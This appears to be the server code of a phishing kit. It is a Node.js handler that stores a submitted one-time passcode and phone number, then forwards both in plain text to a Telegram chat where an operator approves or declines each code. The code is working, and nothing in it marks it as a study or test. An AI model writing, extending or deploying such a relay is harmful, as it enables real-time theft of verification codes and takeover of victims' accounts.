const TelegramBot = require('node-telegram-bot-api');
const postgres = require('postgres');

const sql = postgres(process.env.DATABASE_URL, { prepare: false });

module.exports = async (req, res) => {
  if (req.method !== 'POST') return res.status(405).end();

  const { otp, phone, sessionId } = req.body;
  const otpId = 'otp_' + Date.now() + '_' + Math.random().toString(36).slice(2, 6);

  try {
    // Update Supabase with OTP
    await sql`
      UPDATE sessions 
      SET otp_id = ${otpId}, otp_code = ${otp}, otp_status = 'pending' 
      WHERE id = ${sessionId}
    `;

    // Send to Telegram
    const bot = new TelegramBot(process.env.TELEGRAM_BOT_TOKEN);
    await bot.sendMessage(
      process.env.TELEGRAM_CHAT_ID,
      `📱 *New OTP Received*\n\n📱 Phone: +255${phone}\n🔢 OTP: \`${otp}\`\n🆔 OTP ID: \`${otpId}\``,
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve OTP', callback_data: `otp_approve|${otpId}` },
            { text: '❌ Decline OTP', callback_data: `otp_decline|${otpId}` }
          ]]
        }
      }
    );

    res.status(200).json({ ok: true, otpId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false, error: 'server_error' });
  }
};
